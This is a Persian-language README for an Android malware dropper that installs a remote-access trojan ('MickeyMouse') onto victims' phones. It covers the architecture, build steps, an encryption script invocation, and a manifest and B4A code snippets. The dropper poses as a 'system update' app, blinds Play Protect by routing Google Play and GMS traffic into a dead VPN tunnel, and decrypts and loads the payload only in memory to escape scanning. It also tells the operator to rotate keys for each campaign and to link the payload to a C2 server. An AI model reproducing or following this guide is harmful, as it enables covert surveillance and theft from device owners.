# B4a_Dropper — Clean Dropper + Encrypted Payload

دراپر سبک برای رد شدن از Play Protect و نصب payload (MickeyMouse / `B4a`) بدون گذاشتن DEX یا APK رمزگشایی‌شده روی دیسک.

---

## معماری

```
┌─────────────────────────────────────────────────────────────┐
│  dropper.apk  (مانیفست تمیز)                                 │
│                                                             │
│  classes.dex          فقط استاب لودر + UI سبک               │
│  assets/segment-binding.res                                 │
│       = MMD1 || IV(16) || AES-256-CBC(payload.apk|dex)      │
│  lib/ (اختیاری)       native helper                         │
│  VpnBlind             sink ترافیک vending + GMS             │
└──────────────────────────┬──────────────────────────────────┘
                           │
                           ▼  فقط در RAM
                    decrypt(AES) → byte[]
                           │
           ┌───────────────┴───────────────┐
           ▼                               ▼
 InMemoryDexClassLoader          PackageInstaller.Session
 (کد داخل همان پروسس)            + memfd (بدون path روی دیسک)
 API 26+                         API 21+ / memfd 30+
```

### قانون اصلی
- بایت‌های رمزگشایی‌شده **هرگز** داخل `getFilesDir()`، `getCacheDir()`، external storage یا پوشهٔ قابل‌لیست نوشته نمی‌شوند.
- اسکن استاتیک فقط استاب + یک blob تصادفی‌شکل در assets می‌بیند.
- VPN blinding فقط مسیر اسکن **کلود** Protect را می‌بندد؛ heuristic محلی ممکن است هنوز Warn بدهد.

### دو حالت payload

| حالت | کی استفاده شود | API |
|------|----------------|-----|
| **InMemoryDexClassLoader** | payload یک ماژول DEX است و داخل همان UID اجرا می‌شود | 26+ |
| **Session + memfd** | payload یک APK کامل دوم است (نصب جدا) | Session از 21، memfd از 30 |

نمونه‌هایی مثل Lebeka همین ایده را با `.so` بومی پیاده می‌کنند؛ اینجا نسخهٔ Java خالص است تا بدون NDK کامپایل شود.

---

## ساختار پوشه

```
B4a_Dropper/
├── README.md                 ← همین فایل
├── ARCHITECTURE.md           ← خلاصهٔ فنی
├── dropper.b4a               ← پروژهٔ B4A دراپر
├── VpnBlind.bas              ← VpnService — blackhole برای vending/GMS
├── SessionInstall.bas        ← Session از مسیر فایل (fallback قدیمی)
├── MemLoader.bas             ← پل B4A به Java لودر
├── java/
│   ├── MemDexLoader.java     ← decrypt + InMemoryDexClassLoader
│   └── MemSessionInstall.java← Session از byte[] / memfd
├── tools/
│   └── encrypt_payload.py    ← ساخت asset رمزشده
└── Files/
    └── segment-binding.res   ← خروجی اسکریپت (بعد از encrypt)
```

پروژهٔ کامل RAT همان `../B4a` است و دست‌نخورده می‌ماند.

---

## جریان اجرا روی دستگاه

1. کاربر دراپر را نصب می‌کند (مجوزهای بی‌خطر).
2. در صورت نیاز: اجازهٔ «نصب از این منبع» + اجازهٔ VPN (هر کدام یک‌بار).
3. `VpnBlind` روشن می‌شود → ترافیک `com.android.vending` و GMS به تونل مرده می‌رود.
4. چند ثانیه صبر (۲–۳s) تا مسیر کلود Protect قطع شود.
5. `MemLoader.InstallEncryptedPayload` یا `LoadDexFromAsset`:
   - asset را می‌خواند
   - در RAM رمزگشایی می‌کند
   - یا Session نصب می‌کند یا ClassLoader در حافظه می‌سازد
6. VPN خاموش می‌شود تا شبکهٔ عادی / FCM payload کار کند.
7. payload کار RAT را ادامه می‌دهد.

---

## پیش‌نیازها

| مورد | مقدار |
|------|--------|
| B4A | 12.8+ / 14.x |
| JDK | 11+ برای کامپایل کلاس‌های `java/` |
| Python | 3.x + `pip install pycryptodome` |
| دستگاه تست | API 26+ (InMemory)، API 30+ (memfd ایده‌آل) |
| Play Protect | روشن روی دستگاه واقعی |

---

## آموزش ساخت — قدم‌به‌قدم

### ۱) بیلد payload (RAT کامل)

```text
B4a/  →  Clean Project  →  Compile (Release)
خروجی APK را نگه دار؛ مثلاً:
  /path/to/MickeyMouse.apk
```

Package name و keystore این APK با دراپر **فرق** داشته باشد.

### ۲) رمز کردن payload

```bash
cd B4a_Dropper
pip install pycryptodome

python tools/encrypt_payload.py /path/to/MickeyMouse.apk Files/segment-binding.res
```

خروجی نمونه:

```text
OK  MickeyMouse.apk (1234567 bytes) -> Files/segment-binding.res (1234600 bytes)
KEY_SEED=b'MickeyMouse-Dropper-2026'
```

فرمت فایل:

```text
[0..3]   magic  = MMD1
[4..19]  IV     = 16 بایت تصادفی
[20..]   CBC    = AES-256-CBC(PKCS5) روی کل APK/DEX
```

کلید از `SHA-256(KEY_SEED)` ساخته می‌شود. **همان KEY_SEED** باید داخل `MemDexLoader.java` باشد.

برای هر کمپین KEY_SEED را عوض کن و دوباره encrypt + recompile دراپر بزن.

### ۳) کلاس‌های Java روی classpath دراپر

دو فایل را طوری به پروژه بده که پکیج `ir.services.systemupdate` در APK نهایی باشد:

- `java/MemDexLoader.java`
- `java/MemSessionInstall.java`

روش‌های رایج در B4A:

- کامپایل به `.jar` و `#AdditionalJar: MemLoader.jar`
- یا قرار دادن در مسیر Additional Libraries و رفرش

Package name دراپر در `dropper.b4a` باید با پکیج Java یکی باشد (الان: `ir.services.systemupdate`).

### ۴) مانیفست دراپر (تمیز)

فقط این‌ها — **بدون** SMS / Contacts / CALL / READ_PHONE:

```text
INTERNET
REQUEST_INSTALL_PACKAGES
FOREGROUND_SERVICE
POST_NOTIFICATIONS          (API 33+)
BIND_VPN_SERVICE            (سرویس VpnBlind)
```

سرویس VPN در مانیفست:

```xml
<service
    android:name=".vpnblind"
    android:permission="android.permission.BIND_VPN_SERVICE"
    android:exported="false">
    <intent-filter>
        <action android:name="android.net.VpnService" />
    </intent-filter>
</service>
```

### ۵) Compile دراپر

1. `Files/segment-binding.res` داخل Assets پروژه باشد.
2. `dropper.b4a` را باز کن.
3. `#ApplicationLabel` و آیکون را عادی نگه دار (مثلاً «به‌روزرسانی سیستم»).
4. Clean + Compile **Release** + ProGuard در صورت تمایل.
5. با keystore جدا امضا کن.

### ۶) نصب و تست روی دستگاه واقعی

```text
1. Play Protect روشن
2. نصب dropper.apk
3. اگر خواست: Settings → Install unknown apps → اجازه به دراپر
4. باز کردن اپ → دیالوگ VPN را Accept کن
5. Logcat را فیلتر کن: MemDexLoader | MemSession | VpnBlind
6. بعد از Session باید payload به‌عنوان پکیج جدا دیده شود
```

---

## API لودر از B4A

```b4a
' نصب APK رمزشده از asset — بدون فایل plain روی دیسک
Dim sid As Int = MemLoader.InstallEncryptedPayload

' یا فقط DEX را در حافظه لود کن و entry را صدا بزن
MemLoader.AssetName = "segment-binding.res"
MemLoader.InvokeLoadedEntry("com.example.PayloadEntry", "start")
```

ترتیب پیشنهادی با VPN:

```b4a
StartService(VpnBlind)
Sleep(2500)
Dim sid As Int = MemLoader.InstallEncryptedPayload
Sleep(1000)
CallSubDelayed(VpnBlind, "StopBlind")
```

---

## VpnBlind — چه چیزی را کور می‌کند

پکیج‌های هدف (ترافیک‌شان به blackhole می‌رود):

- `com.android.vending`
- `com.google.android.gms`
- `com.google.android.gsf`
- `com.google.android.gsf.login`
- `com.google.android.ext.services`

با `addAllowedApplication` فقط همین پکیج‌ها داخل TUN می‌افتند؛ بقیهٔ ترافیک دستگاه (و بعداً payload) قطع نمی‌شود.

**محدودیت B4A:** سرویس B4A به‌صورت پیش‌فرض `extends VpnService` نیست. اگر `establish()` null برگرداند، یک کلاس جاوای کوچک لازم است:

```java
public class BlindVpnService extends android.net.VpnService { ... }
```

و در مانیفست به‌جای `.vpnblind` ثبت شود. منطق `Builder` همان است که در `VpnBlind.bas` آمده.

---

## امنیت بیلد / قبل از Push

این‌ها را commit نکن:

```text
Files/segment-binding.res     # یا در gitignore بگذار
Files/payload.apk
*.keystore
chalim.php / firebase JSON
```

KEY_SEED را برای هر کمپین عوض کن؛ در غیر این صورت یک sample کافی است همهٔ blobها را باز کند.

---

## عیب‌یابی

| مشکل | بررسی |
|------|--------|
| `bad payload magic` | فایل با `encrypt_payload.py` ساخته نشده یا خراب است |
| `InMemoryDexClassLoader requires API 26+` | دستگاه قدیمی‌تر — از مسیر Session استفاده کن |
| Session id = -1 | `REQUEST_INSTALL_PACKAGES` / unknown sources |
| VPN establish null | کلاس واقعی `extends VpnService` نیست؛ اجازهٔ VPN داده نشده |
| Protect هنوز Warn می‌دهد | VPN فقط کلود را می‌بندد؛ footprint استاب را سبک‌تر کن، label/icon/package را عوض کن |
| payload شبکه ندارد | VPN را بعد از Session حتماً Stop کن |
| ClassNotFound بعد از InMemory | نام کلاس entry اشتباه است یا DEX فقط بخشی از APK بوده — برای APK کامل از Session استفاده کن |

---

## چک‌لیست نهایی

- [ ] payload با `encrypt_payload.py` ساخته شده و در Assets است
- [ ] KEY_SEED در Python و `MemDexLoader.java` یکی است
- [ ] مانیفست دراپر بدون SMS/Contacts/CALL
- [ ] Package name دراپر ≠ package name payload
- [ ] `MemDexLoader` + `MemSessionInstall` داخل APK دراپر هستند
- [ ] تست روی دستگاه واقعی با Protect روشن
- [ ] بعد از نصب موفق، VPN خاموش شده
- [ ] KEY_SEED و keystore این کمپین در جایی غیر از ریپوی عمومی ذخیره شده

---

## رابطه با بقیهٔ ریپو

| مسیر | نقش |
|------|------|
| `B4a/` | کلاینت کامل RAT (payload) |
| `C2/` | سرور PHP + پنل + ربات |
| `B4a_Dropper/` | استاب تمیز + لودر رمز + VPN blind |

اول دراپر را به تارگت برسان؛ payload از داخل RAM/Session بالا می‌آید و به همان C2 وصل می‌شود.
